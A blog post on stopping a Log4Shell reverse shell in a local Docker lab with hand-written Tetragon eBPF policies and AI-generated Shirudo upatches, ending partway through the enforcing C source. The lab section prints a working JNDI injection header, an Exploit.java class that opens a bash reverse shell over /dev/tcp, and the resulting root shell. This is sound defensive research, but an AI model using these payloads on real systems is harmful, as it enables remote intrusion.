---
layout: post
title: "Can AI write eBPF rules? Stopping Log4Shell with Tetragon and Shirudo"
date: 2026-12-10
description: "I stopped a Log4Shell reverse shell with a hand-written Tetragon policy, then had GLM 5.3 write, sign and test Shirudo upatches for the same attack in about 30 minutes. Writing the rule is no longer the hard part; knowing it blocks the attack and nothing else is."
---

A few weeks ago, OpenAI, in collaboration with Cisco, published an interesting tool called Shirudo. It's an open-source Linux runtime that uses eBPF to deploy temporary vulnerability shields without system restarts.

This instantly raises the question of how easy it really is to create such temporary policies, and which malware and attacks they could be written against. Trying to answer this question led me down a bit of a rabbit hole. In this blog post, I share my understanding of eBPF using a practical case, Log4Shell, use Shirudo with GLM 5.3 to create the same policies again and try to understand / define the possible degrees of automation.

## How does eBPF work?
eBPF is a technology that allows sandboxed programs to run in a privileged context. It's built into the Linux kernel. These sandboxed programs are event-driven and run when the kernel or an application passes a certain hook point. Pre-defined hooks include system calls, function entry/exit, kernel tracepoints, network events, and several others.

Source: [What is eBPF?](https://ebpf.io/what-is-ebpf/), ebpf.io.

<pre class="mermaid center">
flowchart LR
    App["Application process<br/>(e.g. a Java service)"]
    Agent["User-space agent"]
    subgraph Kernel["Linux kernel"]
        Hook["Hook point<br/>syscall, LSM hook,<br/>tracepoint, network event"]
        Prog["eBPF program"]
        Maps[("eBPF maps<br/>rules and state")]
    end
    App -->|"1. system call<br/>(execve, connect, open...)"| Hook
    Hook -->|"2. runs"| Prog
    Prog -->|"3. looks up"| Maps
    Prog -->|"4. verdict: allow, deny or kill"| App
    Agent -->|"writes rules"| Maps
    Prog -.->|"events"| Agent
</pre>

<script type="module">
  import mermaid from "https://cdn.jsdelivr.net/npm/mermaid@11.4.1/dist/mermaid.esm.min.mjs";
  mermaid.initialize({ startOnLoad: true, theme: "neutral" });
</script>

*Simplified flow of an eBPF program attached to a kernel hook. Only some hooks, such as LSM (Linux Security Modules) hooks, can deny a call. The other hooks can observe the call or kill the process.*

Rules can vary in complexity in several ways:

1. **Single-event match:** E.g. "Kill anyone reading `/etc/shadow`"
2. **Context-aware:** Lets you combine the process tree (parent, grandparent), user, Linux capabilities, container or Kubernetes labels, and namespace. E.g.: "Deny `ptrace` unless the caller is the debugger image and runs in namespace `dev`."
3. **Stateful sequences:** Allows the sandboxed program to remember earlier events in a map, keyed by process ID or container. A drop-and-execute rule, for example:
    1. The process writes a new file, so it's marked in the map.
    2. It makes that file executable with `chmod +x`, so the mark is upgraded.
    3. It runs the file, so the exec is denied and an alert goes out.
4. **Rate-based:** Allows per-container counters, such as more than 200 file renames per second (ransomware behaviour) or more than 50 failed connections per second (a port scan from a compromised pod).
5. **Integrity checks:** In LSM programs, the kernel can hash a binary before it runs (with helpers like `bpf_ima_file_hash`). That lets you allow only executables whose hash is on a list.

## What attacks can eBPF mitigate?
Knowing that a hook must be triggered for an eBPF program to run, and knowing which types of rules eBPF supports, we can roughly estimate the types of attacks it could stop.

In many cases, exploiting a vulnerability alone doesn't guarantee that any eBPF program is triggered. This is because the exploitation often stays inside the application process, so anything that gets loaded or leaked there doesn't trigger eBPF either.

**An eBPF program can only stop an attack that makes the kernel do something unusual for the application**. Unusual means starting a new process, connecting to a new address, or reading a file the application never touches. Attacks that only use what the application already does still pass through the kernel, but they look like normal traffic. A SQL injection, for example, sends its query over the same database connection as every normal query. The table below rates common vulnerability classes by how likely an eBPF rule is to stop them.

*Disclaimer:* The ratings depend on how the application runs. For example, in a Java application the attacker's code can load new classes and run entirely inside the JVM (such as an in-memory web shell) without the kernel seeing anything unusual. A compiled Rust binary, by contrast, can't load new code that easily. This pushes an attacker more often toward actions the kernel sees, such as starting a shell.

| Vulnerability class | What the attacker does | Chance eBPF stops it | Why |
|---|---|---|---|
| Remote code execution (e.g. Log4Shell) | Runs a shell, a crypto miner or a C2 implant | High | Starting a process and opening a connection both pass through kernel hooks |
| Unsafe deserialization | Sends crafted data that the app turns into objects. These objects run code, which usually ends in a command or an outbound connection | High | Same as above |
| Container escape or privilege escalation | Tries to become root or reach the host: namespace and capability changes, unusual syscalls | Medium | These syscalls are visible, but a kernel exploit can switch eBPF off |
| Path traversal or arbitrary file read (e.g. `../../etc/passwd`) | Reads system files and secrets | Medium | A rule can block reads of sensitive files, unless the app legitimately reads that secret |
| Server-side request forgery (SSRF) | Makes the server call internal services or the cloud metadata endpoint | Medium | Blocking the cloud metadata IP is easy but not internal services the app already uses |
| Code execution that stays in memory (e.g. an in-memory web shell) | Uses the app's own connections and files | Low | Once running, it starts no new process and opens no new connection |
| Application logic flaws: SQL injection, broken authentication, IDOR (insecure direct object references), business logic | Uses the app's normal paths: same process, same database connection | Low | The syscalls look exactly like normal traffic |
| Cross-site scripting (XSS) | Runs a script in the victim's browser | Low | The code runs in the user's browser, not on the server |
{: .center}

## Using eBPF against Log4Shell (JNDI RCE)

### Lab and exploit
To test eBPF we create a new Ubuntu VM using Lima:

```bash
limactl create --name=ebpf --vm-type=vz --cpus=4 --memory=8 --mount-only ~/ebpf-lab:w --tty=false template:ubuntu-lts
limactl start ebpf
```

We'll install a vulnerable lab, packaged in a Docker container, that runs a version of Log4j vulnerable to JNDI remote code execution (RCE), also known as CVE-2021-44228 (Log4Shell).

JNDI (Java Naming and Directory Interface) is a Java API that looks up objects by name in a directory service, such as LDAP. Log4j 2.14.1 has a feature called lookups: when it writes a log message, it replaces expressions like `${...}` with a value. One of these lookups is `${jndi:...}`, which makes Log4j fetch an object from the given address. The application in the lab logs the `X-Api-Version` request header, so an attacker who sends `${jndi:ldap://attacker-ldap:1389/Exploit}` in that header makes the application contact the attacker's server.

The exploit chain then works as follows:

1. Log4j sends an LDAP request to the attacker's LDAP server (`attacker-ldap:1389`).
2. The LDAP server answers with a reference: the class `Exploit` is available at `http://attacker-http:8000/`.
3. Java downloads `Exploit.class` from the attacker's HTTP server, loads it and runs its code inside the application process.

*Note:* Since JDK 8u191, Java refuses to load classes from a remote address by default (`com.sun.jndi.ldap.object.trustURLCodebase=false`). In the lab this flag is set to `true` so that the full chain still works on JDK 17.


Installing the vulnerable Docker container:

```bash
limactl shell ebpf
sudo docker build -t log4j-lab-vuln ~/ebpf-lab/04-log4j-lab/app
sudo docker run -d --name log4j-vuln -p 8080:8080 log4j-lab-vuln
```

The lab builds and runs exactly these containers:

| Container | Image | Role |
|---|---|---|
| `log4j-vuln` |  `eclipse-temurin:17-jdk` + `log4j-core`/`log4j-api`  from Maven Central | Vulnerable app on `:8080` |
| `log4j-attacker-ldap` | `maven:3.9-eclipse-temurin-17`  | LDAP ref server on `:1389` |
| `log4j-attacker-http` | `python:3-alpine` running `python -m http.server 8000` | Serves `Exploit.class` on `:8000` |
{: .center}

We can curl `log4j-vuln`:

```text
test@test-macbook-pro-3 ~ % curl http://localhost:8080/
ok
```

With these containers running, we can start exploiting `log4j-vuln` by first creating our payload, `Exploit.java`, that will produce two kernel-visible events:

- **New process:** `Runtime.getRuntime().exec(...)` runs when the payload's `Exploit` class is loaded into the Java process. This creates a `bash` child process under the parent `java` process inside the `log4j-vuln` container.
- **Reverse connection:** the `bash -i ...` command opens a socket and calls `connect()` to the listener.

Our `Exploit.java` source, compiled to `Exploit.class`:

```java
public class Exploit {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c",
                "bash -i >& /dev/tcp/<LISTENER_IP>/<LISTENER_PORT> 0>&1"});
        } catch (Exception e) { e.printStackTrace(); }
    }
}
```

The exploit sequence in the VM kernel will be: `java` → `execve(bash)` → `connect(listener)` → shell I/O on the socket.

Using curl, we inject the payload via the header:

```bash
curl http://localhost:8080/ -H 'X-Api-Version: ${jndi:ldap://attacker-ldap:1389/Exploit}'
```

Attack terminal output:

```text
test@test-macbook-pro-3 ~ % curl http://localhost:8080/ -H 'X-Api-Version: ${jndi:ldap://attacker-ldap:1389/Exploit}'
ok
test@test-macbook-pro-3 ~ %
```

Listener terminal output:

```text
test@test-macbook-pro-3 ~ % nc -lvn 4444
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
root@27dd8cb4b6d7:/opt# whoami
whoami
root
```

### Configuring eBPF
As explained above, the payload `Exploit.java` produces two kernel-visible events: the first creates a new process, which is visible at `sys_enter_execve` / `sched_process_exec`, and the second opens a new connection, which is visible at `sys_enter_connect` / `socket_connect` (the LSM hook).

This means we can write a simple eBPF policy that raises an alert, using Cilium Tetragon. The following policy does that:

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: "alert-connect-allowlist"
spec:
  kprobes:
  - call: "tcp_v4_connect"
    syscall: false
    args:
    - index: 0
      type: "sock"
    - index: 1
      type: "sockaddr"
    selectors:
    - matchArgs:
      - index: 1
        operator: "NotSPort"
        values: ["53", "80", "443"]
```

This policy alarms on outbound TCP connects to any port except the allowlist (53, 80, 443).

The Log4Shell exploit produces four alerts:

```json
{"time":"2026-12-08T22:24:40.617344837Z","proc":"/usr/bin/docker-proxy","parent":"/usr/bin/dockerd","dest":[{"family":"AF_INET","addr":"172.18.0.3","port":8080}]}
{"time":"2026-12-08T22:24:40.637685421Z","proc":"/opt/java/openjdk/bin/java","parent":"/usr/local/bin/containerd-shim-runc-v2 (deleted)","dest":[{"family":"AF_INET","addr":"172.18.0.2","port":1389}]}
{"time":"2026-12-08T22:24:40.672014885Z","proc":"/opt/java/openjdk/bin/java","parent":"/usr/local/bin/containerd-shim-runc-v2 (deleted)","dest":[{"family":"AF_INET","addr":"172.18.0.4","port":8000}]}
{"time":"2026-12-08T22:24:40.679283460Z","proc":"/bin/bash","parent":"/bin/bash","dest":[{"family":"AF_INET","addr":"192.168.5.2","port":4444}]}
```

The `/bin/bash` on `"port":4444` alert is the suspicious one where the reverse shell dials back, the `"port":1389` is the JNDI LDAP lookup, the `"port":8000` fetches `Exploit.class`, and the `docker-proxy` on `"port":8080` is just infrastructure noise.

The alert information also helps us optimize the policy further. With the support of GLM 5.3, we can create a more powerful, layered eBPF policy that reduces false positives and lets us enforce as well.

The following prompt was sent:

```text
Create a Tetragon TracingPolicy to detect Log4j exploitation by monitoring `sys_enter_execve` and `sys_enter_connect` syscalls triggered by a Bash RCE payload and reverse shell
```

Because Tetragon can't mix hook types in one policy, two files were created:

1. `detect-log4j-rshell-exec.yaml`

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: "detect-log4j-rshell-exec"
spec:
  kprobes:
  - call: "security_bprm_check"
    syscall: false
    args:
    - index: 0
      type: "int"            # linux_binprm * - not decodable; declared int
    selectors:
    - matchBinaries:
      - operator: "In"
        values:
        # the vulnerable JVM (victim container) ...
        - "/opt/java/openjdk/bin/java"
        # ... and the JDK's process-spawning helper it execs (whose own
        # exec = the payload the exploit spawned)
        - "/opt/java/openjdk/lib/jspawnhelper"
      matchActions:
        - action: "SigKill"
```

This hooks the `security_bprm_check` kprobe, which fires pre-exec, so `matchBinaries` matches the caller. It matches `java` and `jspawnhelper`, which in the victim container only exec when the app is exploited.

2. `detect-log4j-rshell-connect.yaml`

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: "detect-log4j-rshell-connect"
spec:
  kprobes:
  - call: "tcp_v4_connect"
    syscall: false
    args:
    - index: 0
      type: "sock"              # socket: family/type/protocol/cookie/state
    - index: 1
      type: "sockaddr"          # destination the shell dialed (pre-NAT)
    selectors:
    - matchBinaries:
      # the connecting process is a shell
      - operator: "In"
        values:
        - "/bin/bash"
        - "/usr/bin/bash"
        - "/bin/sh"
        - "/bin/dash"
        - "/usr/bin/dash"
      matchArgs:
      # ... and the destination port is outside the allowlist
      - index: 1
        operator: "NotSPort"
        values:
        - "53"
        - "80"
        - "443"
      matchActions:
        - action: "SigKill"
```

Sending the payload with curl (from above), with no `matchActions: [{action: "SigKill"}]` in either policy, gives the following alerts only:

```json
{"policy":"detect-log4j-rshell-exec","proc":"/opt/java/openjdk/bin/java","parent":"/opt/java/openjdk/bin/java"}          <- JVM starts spawning (forked child still java)
{"policy":"detect-log4j-rshell-exec","proc":"/opt/java/openjdk/lib/jspawnhelper","parent":"/opt/java/openjdk/bin/java"}  <- JDK helper execs the payload
{"policy":"detect-log4j-rshell-connect","proc":"/bin/bash","parent":"/bin/bash","dest":[{"addr":"192.168.5.2","port":4444}]}  <- the callback dial
```

Adding `matchActions: [{action: "SigKill"}]` at `tcp_v4_connect` kills the shell mid-dial, so the listener never sees a connection:

```json
{"policy":"detect-log4j-rshell-exec","action":"KPROBE_ACTION_POST","proc":"/opt/java/openjdk/bin/java","parent":"/opt/java/openjdk/bin/java","dest":[]}
{"policy":"detect-log4j-rshell-exec","action":"KPROBE_ACTION_POST","proc":"/opt/java/openjdk/lib/jspawnhelper","parent":"/opt/java/openjdk/bin/java","dest":[]}
{"policy":"detect-log4j-rshell-connect","action":"KPROBE_ACTION_SIGKILL","proc":"/bin/bash","parent":"/bin/bash","dest":[{"family":"AF_INET","addr":"192.168.5.2","port":4444}]}
```

Adding `matchActions: [{action: "SigKill"}]` at `security_bprm_check` instead kills the payload before it runs:

```json
{"policy":"detect-log4j-rshell-exec","action":"KPROBE_ACTION_SIGKILL","proc":"/opt/java/openjdk/bin/java"}
```

The application still runs:

```text
test@test-macbook-pro-3 ~ % curl http://localhost:8080/
ok
```

## Using eBPF with Shirudo
Shirudo is an add-on that teaches any LLM to write eBPF rules properly. You give it a CVE that needs a rule, and the LLM agent follows the skill to write the eBPF policy against the right LSM hook, then builds, signs, and tests it. A human reviews the result, and it's only loaded if it's also signed with a key backed by the TPM.

Let's dig right in!

### Setup and run
First I create the `shirudo-dev` VM from Shirudo's own Lima template:

```bash
git clone https://github.com/shirudo-dev/shirudo.git ~/ebpf-lab/shirudo
limactl start --name=shirudo-dev --param checkout="$PWD" infra/lima/shirudo.yaml
limactl shell shirudo-dev
```

Then I fetch the test kernel and build Shirudo:

```bash
test -r /dev/kvm && test -w /dev/kvm && echo kvm ok # nested virtualization works
ulimit -l                                           # must say: unlimited
testing/vm/kernel-artifact.sh fetch                 # Shirudo's patched bpf-next test kernel
make                                                # the shirudo binary
make shirudo-build                                  # operator helper that compiles and signs
export PATH="$PWD:$PWD/tools/shirudo-build:$PATH"
make -C testing vm VM_NAME=quickstart               # boot the protected test target (QEMU + swtpm)
```

With this in place, I can use an LLM provider to drive Shirudo to create eBPF rules (also called shields), sign them, and load them.

The following **prompt** was run with GLM 5.3 in Mistral Vibe, with access to Shirudo:

```text
Write a Shirudo upatch against Log4Shell (CVE-2021-44228). First read
.agents/skills/upatch/SKILL.md and follow it.

Block: java starting a shell (/bin/sh, bash, curl, nc) and java connecting to LDAP/RMI
ports (389, 1389, 1099, 4444). Allow everything else java does. Use LSM hooks.

Make two versions in my-upatches/log4shell/: one that only logs, one that blocks.
Sign both with shirudo build and test them on the test VM, the logging one first.
Show the attack is blocked and normal java still works then unload.
If anything fails, stop and show me.
```

GLM 5.3 took about 30 minutes end-to-end to create the policies using the process above and validate them. It took me more than an hour to understand and write a simple Tetragon policy.

### What the agent produced
The agent created both upatches, signed and tested them on the Shirudo test VM, the logging one first and the blocking one second.

What's in `shirudo/my-upatches/log4shell/`:

| File | Purpose |
|---|---|
| `common.h` | Shared matching logic: task is java/jspawnhelper (comm), image basename in {sh, bash, dash, curl, nc}, destination port in {389, 1389, 1099, 4444} (IPv4 + IPv6) |
| `log4shell-log.bpf.c` | Logs: counts matches in the events map, allows everything |
| `log4shell-block.bpf.c` | Blocks: same matches, denies with -EACCES |
| `README.md`, `test.sh` | Policy doc + the guest test script |
| `log4shell-log.upatch`, `log4shell-log.unload.upatch`, `log4shell-block.upatch`, `log4shell-block.unload.upatch` | Signed artifacts + unload directives |
{: .center}

Both use LSM hooks per the spec: `lsm/bprm_check_security` (the exec, where the caller is still java) and `lsm/socket_connect` (the dial, pre-TCP). Everything else java does passes untouched.

Test results on the Shirudo test VM (no JVM there — the victim is a copy of bash named java, which is what the upatches match; per the skill, the code is written for preemptible RCU, the weakest guarantee):

Output of the log version:

```text
-> { exec_count=2, connect_count=1, last_port=1389, last_addr=127.0.0.1, last_image="sh" }
```

Output of the block version:

```text
attack 1: java starts /bin/sh   → /bin/sh: Permission denied, shell rc=126
attack 2: java dials LDAP 1389  → /dev/tcp/127.0.0.1/1389: Permission denied
normal java: builtins ✓, exec of allowed binary (ls) rc=0 ✓, connect to port 22 rc=0 ✓
control: non-java process starting /bin/sh → rc=0 (rule is scoped to java)
```

Both loads and unloads went through the full signed-loader path.

*Note:* I didn't test the upatches against the real Log4Shell exploit. The Shirudo test VM runs no JVM and no Docker lab, so the "java" in these results is a copy of bash named java. The upatches match the process name (`comm`), so this proves that the hooks and the matching work, not that they stop the real exploit chain. A real JVM runs the vulnerable code in worker threads, which can carry their own names instead of `java`. Testing the upatches against the Docker lab is the next step.

### How `shirudo build` turns the C into a signed upatch
The three C files are only source. `shirudo build` turns each `.bpf.c` into a loadable, signed artifact in four steps:

1. **Compile.** clang compiles the program (`-mcpu=v4 -fno-jump-tables`) against the target kernel's `vmlinux.h`, producing a CO-RE BPF object.
2. **gen_loader.** Rather than ship the raw object, it's run through libbpf's `gen_loader`, which emits a small loader program plus a data blob; together they recreate the maps and load the programs on the target. These are the `Loader instructions` and `Loader data` in the table below.
3. **Sign.** It takes the SHA-256 of the loader-plus-data payload and signs it with the operator's ML-DSA-87 key (a post-quantum signature of ~4.8 KiB) in a detached CMS, alongside `cert.der`.
4. **Package.** It writes the `.upatch` container: a header (magic, payload SHA-256, loader offset and length, signature offset and length) followed by the loader, the data and the signature. The signature covers the loader and data, not the header.

The signing key stays on the operator side only:

```text
signing_key.pem   6774 bytes   the private ML-DSA-87 key
cert.der          7457 bytes   subject=issuer=CN=shirudo, Signature/Public Key Algorithm: ML-DSA-87
```

So each upatch is really two artifacts. The `.unload.upatch` is built separately with `--unload <name> --payload-sha256 <digest>`.

**Important:** it's a signed UNLOAD directive bound to the exact payload digest of its load artifact, so only the holder of the signing key can authorize removing that specific upatch.

What's inside each artifact (`shirudo upatch info`, verbatim):

| Field | `log4shell-log` | `log4shell-block` |
|---|---|---|
| Type / Payload type | LOAD / bpf | LOAD / bpf |
| Payload sha256 | `31a2986b46d3d7e9146fa7e455c4960fae6ff68f1c0f4b42f35c51196e3502b3` | `95f48a1f7faaba7064eb8742f7cd16a6aa62cfd108ad4315e37264390f4c7c12` |
| Loader instructions | 2256 (off=360) | 2256 (off=360) |
| Loader data | 10528 bytes | 10648 bytes |
| Signature | 4853 bytes at offset 2616 | 4853 bytes at offset 2616 |
| Signed sections | log4shell-log + attach metadata (336 B) | log4shell-block + attach metadata (336 B) |
{: .center}

Applied on a target with `shirudo-runtime upatch load <name>.upatch`, the runtime verifies the signature against the trusted keyring, runs the loader to create the maps and attach the LSM programs, and measures each state change into a TPM register. `upatch unload <name>.unload.upatch` reverses it.

Load output:

```text
upatch load: signed loader accepted, keyring 905548827, 282 instructions
upatch load: loader ran, 2 maps and 2 programs
```

## Automation levels with AI

Writing an eBPF rule isn't the hard part anymore. An LLM can turn a CVE description into a rule in about half an hour. The hard part is knowing that the rule blocks the attack and nothing else. In my view, there are three levels at which AI can support rule creation.

### Level 1: AI-assisted
The process starts with an engineer asking an AI to write the rule, for example, "write a Cilium Tetragon policy that kills Java when it starts a shell". The engineer then reads the draft and tests it on a staging machine. Finally, the engineer deploys the rule by hand. This saves the writing time, but a human still owns every step.

*Note:* The engineer needs to know enough eBPF to spot a rule that's too broad (it breaks the application) or too narrow (the next variant of the exploit gets through).

### Level 2: Policy as code
Policy as code means that rules live in a Git repository and go through a pipeline, like any other code change. The process starts with the AI writing the rule and opening a pull request. The pipeline then runs four checks:

1. The rule loads on a test machine.
2. The rule blocks a replay of the exploit.
3. The rule blocks nothing when the normal traffic of the application is replayed.
4. The rule runs in log-only mode in production first (it records what it would have blocked), then in enforce mode on a few hosts, and then on all hosts.

Finally, an engineer approves the merge, and a rollback is a simple revert. This moves most of the safety from the engineer reading the rule to the tests.

*Note:* The pipeline is only as good as its replays. If the recorded traffic misses a rare but legitimate path (a monthly batch job, for example), the rule passes every check and still breaks that path.

### Level 3: Closed loop
A closed loop means that no human approves the rule before it's deployed. The process starts when a new CVE comes in. The system finds the hosts that run the vulnerable software, generates the rule, runs the level 2 checks, and switches the rule to enforce mode if the checks pass. Finally, the system removes the rule once the patch is installed, and humans review afterwards. This makes the response as fast as the pipeline.

*Note:* A closed loop changes the risks. First of all, a bad rule breaks production at machine speed, on every host at once. Moreover, the AI reads untrusted input (CVE advisories, exploit code from the internet, and so on), so an attacker could try to steer it into writing a rule that blocks a legitimate service. A closed loop therefore needs hard limits: rules that expire, a cap on how many hosts a new rule reaches at first, and an automatic rollback when error rates go up.


## What I learned

- **A wrong spec gives a rule and tests that agree with each other and are both wrong.** The upatch blocks java connecting to port 4444. But in the real chain, java never dials 4444; bash does, after it's started (see the Tetragon log above). That part of the rule can never fire. It came from my prompt, the agent followed it faithfully, and its tests were built from the same assumption, so they passed.
- An eBPF rule only helps when the attack makes the kernel do something new for the application. An in-memory web shell would pass the same rules unnoticed.
- GLM 5.3 wrote, signed and tested both upatches in about 30 minutes. However, its tests couldn't show that the rule stops the real attack.
- Shirudo isn't just a skill that teaches an LLM to write eBPF rules. It's a runtime that only loads signed upatches and records every change in the TPM; the agent skill is one part of it.

## Limitations

- **One lab, one payload.** All results come from my own reverse shell on port 4444. A payload that dials out on port 443 would pass every port-based rule in this post.
- **30 minutes vs. one hour isn't a fair comparison.** In my hour, I learned eBPF and Tetragon. The agent's 30 minutes didn't include validating the rule against the real exploit.
- **"Allow everything else java does" isn't true in an enterprise.** Blocking java from connecting to port 389 breaks any Java application that authenticates against Active Directory over LDAP, which is common.
- **Shirudo was not tested on a real JVM.** The Shirudo test VM runs no JVM, so I tested the upatches against a copy of bash named java. This shows that the hooks work, not that they stop the real Log4Shell exploit.
- **Rules match names.** The Tetragon policies match binary paths, and the Shirudo upatches match the process name and the basename of the started binary. A payload that copies the shell to a new name (e.g. `/tmp/x`) and runs it would get through.

## Annex

### eBPF source: `my-upatches/log4shell/`

The upatch sources the agent wrote, in full. `common.h` holds the matching logic; the two `.bpf.c` files share it and differ only in what a match does — record it, or deny with `-EACCES`.

#### `common.h`

```c
/* SPDX-License-Identifier: GPL-2.0 OR BSD-2-Clause */
/*
 * Shared matching logic for the log4shell upatches (CVE-2021-44228).
 *
 * The Log4Shell chain in the kernel, after the victim's log4j evaluates
 * ${jndi:ldap://...} and the JVM fetches and runs the attacker's class:
 *
 *   java --exec--> jspawnhelper --exec--> sh/bash/curl/nc   (payload runs)
 *   java --connect--> LDAP/RMI port 389/1389/1099           (JNDI fetch)
 *
 * A java task (or jspawnhelper, the helper the JDK execs to spawn the
 * payload) that starts a shell or fetch tool, or dials one of the
 * LDAP/RMI/callback ports, is therefore the exploit's signature. This
 * header only decides whether an exec or a connect matches; the two
 * programs built from it differ in what a match does.
 */

#define AF_INET		2
#define AF_INET6	10
#define EACCES		13

#define PATH_LEN	64
#define NAME_LEN	16

/* Destination ports no JVM needs: LDAP, its common TLS-free port on
 * exploitation hosts, RMI, and the callback port of this lab's payload.
 */
enum {
	PORT_LDAP	= 389,
	PORT_LDAP_ALT	= 1389,
	PORT_RMI	= 1099,
	PORT_SHELL	= 4444,
};

/* One record of what was matched. Counts are updated atomically: runs
 * of the two hooks interleave on one CPU under preemptible RCU and on
 * several, and the last_* fields are diagnostic only.
 */
struct log4shell_event {
	__u64	exec_count;
	__u64	connect_count;
	__u32	last_port;
	__u32	last_addr;
	char	last_image[NAME_LEN];
};

/* A bounded copy instead of __builtin_memcpy: clang lowers the builtin
 * to a memcpy extern, which the CO-RE build has no BTF for. The barrier
 * keeps the loop a loop; without it clang forms the intrinsic anyway. */
static __always_inline void copy_name(char *dst, const char *src)
{
	__u32 i;

#pragma clang loop unroll(disable)
	for (i = 0; i < NAME_LEN; i++) {
		barrier_var(i);
		dst[i] = src[i];
	}
}

/* Is the running task the victim JVM, or the helper it execs a payload
 * through? comm, not the path, is what matches an exploited JVM: the
 * exploit controls no path, only that the caller is java. bpf_strncmp
 * stops at the NUL, so a 16-byte comm never matches a longer name.
 */
static __always_inline bool task_is_java(void)
{
	char comm[NAME_LEN] = {};

	bpf_get_current_comm(comm, sizeof(comm));
	return !bpf_strncmp(comm, sizeof(comm), "java") ||
	       !bpf_strncmp(comm, sizeof(comm), "jspawnhelper");
}

/* The image java is starting: the basename of bprm->filename, which
 * the kernel has already copied in. */
static __always_inline bool image_is_blocked(struct linux_binprm *bprm,
					     char *name, __u32 name_len)
{
	char path[PATH_LEN];
	__u32 i, j, base = 0;
	long len;

	/* Zeroed with a barrier loop, not "= {}": clang lowers the
	 * 64-byte initializer to a memcpy extern the build has no BTF
	 * for. */
#pragma clang loop unroll(disable)
	for (i = 0; i < sizeof(path); i++) {
		barrier_var(i);
		path[i] = 0;
	}
	if (!bprm->filename)
		return false;
	len = bpf_probe_read_kernel_str(path, sizeof(path),
					bprm->filename);
	if (len < 2)
		return false;
	for (i = 0; i < (__u32)len - 1 && i < sizeof(path); i++)
		if (path[i] == '/')
			base = i + 1;
	/* The barriers keep this byte copy a loop: clang recognizes the
	 * idiom and lowers it to a memcpy extern otherwise, which the
	 * CO-RE build has no BTF for. */
#pragma clang loop unroll(disable)
	for (i = base, j = 0; i < (__u32)len - 1 && j < name_len - 1; i++, j++) {
		barrier_var(i);
		barrier_var(j);
		name[j] = path[i];
	}
	return !bpf_strncmp(name, name_len, "sh") ||
	       !bpf_strncmp(name, name_len, "bash") ||
	       !bpf_strncmp(name, name_len, "dash") ||
	       !bpf_strncmp(name, name_len, "curl") ||
	       !bpf_strncmp(name, name_len, "nc");
}

/* The port java is dialing, whatever the address family: sockaddr_in
 * and sockaddr_in6 both carry it two bytes in, in network order. IPv6
 * matches on the port alone, which is what the rule is about. */
static __always_inline bool connect_is_blocked(struct sockaddr *address,
					       int addrlen, __u32 *port,
					       __u32 *addr)
{
	struct sockaddr_in6 sin6;
	struct sockaddr_in sin;
	__u16 family, dst;

	if (!address || addrlen < (int)sizeof(family) ||
	    bpf_probe_read_kernel(&family, sizeof(family),
				  &address->sa_family))
		return false;
	if (family == AF_INET) {
		if (addrlen < (int)sizeof(sin) ||
		    bpf_probe_read_kernel(&sin, sizeof(sin), address))
			return false;
		dst = bpf_ntohs(sin.sin_port);
		*port = dst;
		*addr = bpf_ntohl(sin.sin_addr.s_addr);
	} else if (family == AF_INET6) {
		if (addrlen < (int)sizeof(sin6) ||
		    bpf_probe_read_kernel(&sin6, sizeof(sin6), address))
			return false;
		dst = bpf_ntohs(sin6.sin6_port);
		*port = dst;
		*addr = 0;
	} else {
		return false;
	}
	return dst == PORT_LDAP || dst == PORT_LDAP_ALT ||
	       dst == PORT_RMI || dst == PORT_SHELL;
}
```

#### `log4shell-log.bpf.c`

```c
// SPDX-License-Identifier: GPL-2.0 OR BSD-2-Clause
/*
 * log4shell-log: detection-only upatch for CVE-2021-44228 (Log4Shell).
 *
 * Detects the two events that give Log4Shell away once the victim's
 * log4j has evaluated ${jndi:...} and the JVM runs the attacker's
 * class: a java task (or its jspawnhelper) starting a shell or fetch
 * tool (sh, bash, dash, curl, nc), and a java task connecting to an
 * LDAP/RMI/callback port (389, 1389, 1099, 4444). Every match is
 * counted and the last one recorded in the `events` map; nothing is
 * denied. log4shell-block is the enforcing twin.
 */
#include "vmlinux.h"
#include <bpf/bpf_endian.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include "common.h"

char _license[] SEC("license") = "Dual BSD/GPL";

struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 1);
	__type(key, __u32);
	__type(value, struct log4shell_event);
} events SEC(".maps");

static __always_inline struct log4shell_event *event_record(void)
{
	__u32 key = 0;

	return bpf_map_lookup_elem(&events, &key);
}

SEC("lsm/bprm_check_security")
int BPF_PROG(log4shell_log_exec, struct linux_binprm *bprm, int ret)
{
	struct log4shell_event *ev;
	char name[NAME_LEN] = {};

	if (ret)
		return ret;
	/* Every exec on the machine runs here: the cheapest test, the
	 * task's identity, comes first and lets the rest out. */
	if (!task_is_java())
		return 0;
	if (!image_is_blocked(bprm, name, sizeof(name)))
		return 0;
	ev = event_record();
	if (!ev)
		return 0;
	__sync_fetch_and_add(&ev->exec_count, 1);
	copy_name(ev->last_image, name);
	return 0;
}

SEC("lsm/socket_connect")
int BPF_PROG(log4shell_log_connect, struct socket *sock,
	     struct sockaddr *address, int addrlen, int ret)
{
	struct log4shell_event *ev;
	__u32 port = 0, addr = 0;

	if (ret)
		return ret;
	if (!task_is_java())
		return 0;
	if (!connect_is_blocked(address, addrlen, &port, &addr))
		return 0;
	ev = event_record();
	if (!ev)
		return 0;
	__sync_fetch_and_add(&ev->connect_count, 1);
	ev->last_port = port;
	ev->last_addr = addr;
	return 0;
}
```

#### `log4shell-block.bpf.c`

```c
// SPDX-License-Identifier: GPL-2.0 OR BSD-2-Clause
/*
 * log4shell-block: enforcing upatch for CVE-2021-44228 (Log4Shell).
 *
 * Denies what log4shell-log only records: a java task (or the JDK's
 * jspawnhelper it spawns the payload through) may not start a shell or
 * fetch tool (sh, bash, dash, curl, nc), and may not connect to an
 * LDAP/RMI/callback port (389, 1389, 1099, 4444). Everything else java
 * does passes untouched. User space sees EACCES, "Permission denied".
 * Denials are counted in the `events` map like the logging version's
 * matches, for the record an operator reads afterwards.
 */
#include "vmlinux.h"
#include <bpf/bpf_endian.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include "common.h"

char _license[] SEC("license") = "Dual BSD/GPL";

struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 1);
	__type(key, __u32);
